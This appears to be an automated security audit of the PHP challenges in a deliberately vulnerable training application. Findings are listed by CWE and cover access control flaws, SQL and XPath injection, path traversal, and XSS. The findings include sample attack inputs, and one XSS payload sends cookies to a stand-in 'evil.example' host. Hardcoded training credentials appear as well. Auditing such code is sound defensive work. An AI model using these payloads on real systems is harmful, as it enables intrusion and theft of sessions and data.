
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Broken Access Control via User-Controlled Identity
- **File**: `challenges/single/AccessControlMatrix/index.php:68`
- **CWE**: CWE-639
- **Evidence**:
```php
$userId = $this->getUserId($_POST['user']);
...
if (\jf::Check($resource, $userId)) {
```
- **Explanation**: The application trusts the `user` POST parameter to determine whose permissions are checked, without any authentication or session binding. An attacker can submit `user=Mark&resource=account_manager` to impersonate Mark and pass the access check. This is an authorization bypass allowing privilege escalation.

### [HIGH] RBAC Misconfiguration Grants `account_manager` to `user` Role
- **File**: `challenges/single/AccessControlMatrix/index.php:139`
- **CWE**: CWE-732
- **Evidence**:
```php
\jf::$RBAC->Permissions->Assign($roleId2, $permId5);
```
- **Explanation**: `$roleId2` is the low-privileged `user` role and `$permId5` is the `account_manager` permission. Assigning this sensitive permission to the normal `user` role means any standard user can access the `account_manager` resource, breaking the intended access control matrix.

### [MEDIUM] Reflected XSS in User and Resource Parameters
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [". $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: `$_POST['user']` and `$resource` are interpolated directly into the HTML response without encoding or sanitization. A crafted POST request containing `<script>` in either parameter results in arbitrary JavaScript execution in the victim's browser, enabling session theft, UI redressing, or other client-side attacks.

## challenges/single/BusinessLayerAccessControl/index.php

### [CRITICAL] Missing authorization on View allows unauthorized access to sensitive user data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89`
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
}
```
- **Explanation**: The `View` action is handled before any session or role check and directly passes the attacker-controlled `$_POST['user']` value to `showScreen3()` / `getUsers()`. An attacker can submit `action=View&user=<id>` without logging in, or as any low-privileged user, and retrieve any user's salary, credit card number, card limit, and other PII. This is an Insecure Direct Object Reference / missing authorization vulnerability.

### [HIGH] Missing authorization on Delete allows any authenticated user to delete arbitrary accounts
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-862
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The `Delete` action only prevents a user from deleting themselves; it never verifies that the logged-in user has the `admin` role. Although the UI only shows the Delete button to admins, an attacker can forge a POST request with `action=Delete&user=<id>` while logged in as an employee or manager and delete any other user, including administrators. This is a broken function-level authorization vulnerability.

### [MEDIUM] Plaintext password storage and hardcoded credentials
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:263-267, 305-321`
- **CWE**: CWE-256
- **Evidence**:
```
$userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
```
```
('admin', 'John', 'Wayne', 'john', '129 Third St',
'New York, NY', '610-213-1134', '200000', '4437334565679921', '30000')
```
- **Explanation**: Passwords are stored and compared in plaintext, and default credentials are hardcoded in the `reset()` method. Anyone with access to the source code or database can obtain valid credentials for all accounts, including the admin account. Plaintext password storage is a concrete security weakness that violates credential storage best practices.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication bypass via exception handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:78-91`
- **CWE**: CWE-703
- **Evidence**:
```
try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session is saved at line 76 before the credential check. If any exception occurs while evaluating the credentials (for example, omitting the `password` parameter when PHP notices/warnings are converted to exceptions by the framework), the catch block runs. It neither deletes the session nor displays an error, so the previously saved `username` session value remains and line 99 treats the user as authenticated. An attacker can bypass authentication by causing an exception in the comparison.

### [MEDIUM] Stored XSS in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: `$username` comes from `$_POST['username']` and is stored in the session without sanitization. It is later interpolated into HTML without escaping. An attacker can log in with a username such as `<script>alert(document.cookie)</script>` (using the hardcoded credentials or the fail-open bypass) and the script executes in the victim's browser when the welcome page is rendered. This can be combined with a CSRF-submitted login form to target another user.

### [HIGH] Hard-coded authentication credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "webgoat";
const PASSWORD = "webgoat";
```
- **Explanation**: The application embeds the only valid username and password in source code. Anyone with access to the source (or who guesses the default credentials) can authenticate as the application user. Hard-coded credentials should be removed and replaced with a secure credential store.

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Missing access control on configuration page (Forced Browsing)
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-425
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The configuration page is exposed solely based on the URL path ending in `/conf`. There is no authentication, session, or authorization check before showing the configuration content. An attacker can directly request the `/conf` URL (for example `/index.php?__r=/conf` or the corresponding route) and access the admin configuration page, which advertises the ability to reset the admin password. This is a classic forced browsing / direct request vulnerability that would allow unauthorized access to privileged functionality in a production application.

## challenges/single/ForgotPassword/index.php

### [HIGH] Hardcoded administrative credentials
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The admin username, password-recovery answer, and password are hardcoded in the source code. Anyone who can obtain the source code (via backup files, misconfigured server, or repository access) can directly authenticate as `admin` or complete the password recovery without any guessing. This is a hardcoded-secret weakness that leads to full account compromise.

### [HIGH] Weak password recovery with no rate limiting
- **File**: `challenges/single/ForgotPassword/index.php:71-87`
- **CWE**: CWE-640
- **Evidence**:
```
if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
    // If the submission is correct
    $this->setCompleted(true);

    //Remove the form
    $this->htmlContent = substr($this->htmlContent, 0, strpos($this->htmlContent, "<!--BeginForm-->"));

    //Show the password
    $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
    $this->htmlContent .= $message;
}
```
- **Explanation**: The password-recovery mechanism verifies identity using only a static username and a single low-entropy favorite-color answer. There is no lockout, CAPTCHA, or rate limiting, so an attacker can automate guesses over the small color space and retrieve the admin password. This is a weak password recovery mechanism (CWE-640) and also permits excessive authentication attempts (CWE-307). Impact: full account takeover.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Sensitive cookie set without HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The `unique2u` cookie is set with the `httponly` parameter explicitly set to `false`, making it readable by JavaScript. If an attacker can achieve XSS anywhere on the same origin, they can steal this session-like cookie via `document.cookie` and hijack the session. The later `setcookie(..., true)` only applies after a user submits the form, so the default state of the cookie remains insecure.

## challenges/single/HiddenFields/index.php

### [HIGH] Parameter Tampering of Client-Supplied Price Hidden Field
- **File**: `challenges/single/HiddenFields/index.php:65-68`
- **CWE**: CWE-472
- **Evidence**:
```php
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The `price` value is taken directly from the client-supplied HTTP POST request (originally a hidden form field) and is used to calculate the amount charged. There is no server-side validation, authoritative price lookup, or integrity check. An attacker can intercept the request and change `price` to any value (e.g., `1`, `0`, or a negative number), causing the total charge to be manipulated and the lesson to be completed. In a real payment flow this would allow underpayment or incorrect financial transactions. The server must never trust client-controlled price fields; it should derive the price from a trusted server-side source and validate both `quantity` and `price`.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `challenges/single/LogSpoofing/index.php:67-73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` parameter is reflected directly into the generated HTML page without any HTML encoding or sanitization. The `str_replace("\n", "<br>", $userName)` only converts newline characters; it does not neutralize HTML tags or JavaScript. An attacker can submit a payload such as `<script>alert(document.cookie)</script>` as `username`, and it will be rendered and executed in the victim's browser. This allows session hijacking, UI redressing, or arbitrary actions in the context of the authenticated user.

## challenges/single/NumericSQLInjection/index.php

### [CRITICAL] SQL Injection in numeric station parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
$queryResults = $this->getWeatherInfo($_POST['station']);
...
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The `station` POST parameter is concatenated directly into a SQL query without parameterization, quoting, or validation. An attacker can submit values such as `101 OR 1=1`, `101 UNION SELECT ...`, or other SQL fragments. This allows the attacker to retrieve all rows from the table, bypass the intended lesson logic, and potentially read or modify other database tables depending on the database user's privileges.

### [MEDIUM] Reflected XSS in station parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The `station` POST parameter is echoed directly into the generated HTML without any encoding or escaping. An attacker can submit a value such as `<script>alert(document.cookie)</script>` and the browser will execute it when the page is rendered. Because the request is a form POST, the XSS can also be triggered on a victim via a crafted auto-submitting form, leading to session hijacking or other client-side attacks.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal / Arbitrary File Read
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
if (isset($_POST['file'])) {

    $fileName = $_POST['file'];
    $filePath = $allowedDir.$fileName;

    if (file_exists($filePath)) {
        // Add pre tags so that file is displayed in actual format
        $this->htmlContent .= "$fileName<pre>";
        $this->htmlContent .= file_get_contents($filePath);
        $this->htmlContent .= "</pre>";
```
- **Explanation**: The `file` POST parameter is concatenated directly with the intended allowed directory and passed to `file_get_contents()` without any canonicalization, traversal filtering, or restriction to the allowed directory. An attacker can submit a value such as `../../../../etc/passwd` or `..%2f..%2f..%2fetc%2fpasswd` to read arbitrary files readable by the web server process. This exposes application source code, configuration files, credentials, and other sensitive system files. The `file_exists()` check does not mitigate the traversal because it operates on the same unvalidated path.

## challenges/single/SessionFixation/index.php

### [HIGH] Reflected XSS via unsanitized `$_SERVER` values in generated link
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```
$anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
```
- **Explanation**: `replaceURLInContent()` builds an HTML anchor by interpolating `$_SERVER['HTTP_HOST']` and `$_SERVER['REQUEST_URI']` directly into a single-quoted HTML attribute without any escaping. `REQUEST_URI` is fully attacker-controlled through the request URL, and `HTTP_HOST` can be controlled through the Host header in many deployments. A crafted URL such as `/?x='><script>alert(document.cookie)</script>` breaks out of the attribute and executes arbitrary JavaScript in the victim's browser, enabling session theft or arbitrary actions in the application context.

### [MEDIUM] Stored XSS via unsanitized email content rendered in stage 2
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= $emailContent;
```
- **Explanation**: The attacker-controlled `$_POST['content']` value is saved to the session at line 79 and later appended directly to the HTML response at line 148 without HTML encoding. If the submitted content contains a payload such as `<script>...</script>?SID=x`, it is rendered as raw HTML when stage 2 is displayed. Because the stage 1 form has no CSRF protection, a victim can also be tricked into submitting malicious content, making this a stored XSS that executes in the victim's session context.

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: The application contains hardcoded credentials for the account used in the lesson. Anyone with access to the source code can authenticate as Jane at stage 3 without any guessing or brute force. Hardcoded credentials should be externalized to configuration or environment variables; even in a training application, this is a hardcoded secret in the source.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Authentication Bypass via Predictable/Forgeable Authentication Cookie
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:89-96`
- **CWE**: CWE-565
- **Evidence**:
```php
if (isset($_COOKIE[self::AUTH_COOKIE])) {

    if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
        $this->showWelcomeMessage(self::USERNAME1);
    } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
        $this->showWelcomeMessage(self::USERNAME2);
    } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
        $this->showWelcomeMessage(self::USERNAME3);
        $this->setCompleted(true);
    }
}
```
```php
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The `AuthCookie` is the only proof of authentication and is not tied to a server-side session. Its value is generated by a trivially reversible Caesar-shift-plus-reverse encoding with a hardcoded salt. An attacker can compute a valid cookie for any known username. For example, `encode("alice12345")` returns `65432fdjmb`; setting `AuthCookie=65432fdjmb` authenticates as `alice` without knowing a password, bypassing the login entirely and completing the lesson.

### [MEDIUM] Hardcoded Credentials and Static Salt
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: The source code contains hardcoded usernames and passwords (the password for `webgoat` and `owasp` is the same as the username) and a static salt used for cookie generation. Anyone with access to the source can log in directly as `webgoat`/`owasp` or forge authentication cookies. Hardcoded secrets should be moved to environment/configuration and cookie generation should use a server-side secret and random session identifier.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection allowing authentication bypass and data disclosure
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: The `username` and `pass` POST parameters are concatenated directly into an XPath query without any validation, escaping, or parameterization. An attacker can submit a value such as `' or '1'='1` for the username and any password, turning the query into:
```
/employees/employee[loginID='' or '1'='1' and passwd='x']
```
This matches all employee records, bypasses the login check, and causes the application to display every employee’s `loginID`, `accountno`, and `salary`. The attacker can also use blind XPath injection to extract arbitrary data from the XML document. This is a classic injection vulnerability with direct authentication bypass and sensitive data exposure.

## challenges/single/XSS1/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS1/index.php:68-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
}
```
- **Explanation**: The `pin` parameter is taken directly from `$_POST` and embedded into the HTML response without any escaping or output encoding. Although `is_numeric()` rejects non-numeric values, that check does not sanitize the input; it only routes the value into the error message. An attacker can submit a payload such as `pin=<script>alert(document.cookie)</script>` (which is non-numeric and longer than 3 characters), causing the script to be rendered and executed in the victim's browser. This reflected XSS can be used to steal the `JSESSIONID` cookie, perform actions on behalf of the victim, or access sensitive form fields on the page.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
...
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: The user-supplied `message` parameter is stored in the database via a prepared statement (safe from SQL injection), but when messages are later rendered, the value is concatenated directly into HTML without any escaping or sanitization. An attacker can submit a message such as `<script>document.location='https://evil.example/?c='+document.cookie</script>` or an event-handler payload like `<img src=x onerror=alert(document.cookie)>`. When any user views the page, the payload executes in their browser session, enabling session hijacking, account takeover, or further malicious actions. The output must be HTML-encoded before being inserted into the page.

## challenges/single/XSS3/index.php

### [HIGH] Stored/Reflected XSS via unsanitized `message` parameter
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The `message` POST parameter is passed directly to `addMessage()` with no sanitization, validation, or output encoding. `addMessage()` stores the value for later rendering in the lesson page. An attacker can submit a payload such as `<script>alert(document.cookie)</script>` or `<img src=x onerror=alert(document.domain)>`. When the message is rendered, the payload executes in the victim's browser, enabling session hijacking, UI redressing, or further attacks. Because the POST action lacks CSRF protection, the payload can also be delivered cross-site via an auto-submitting form.
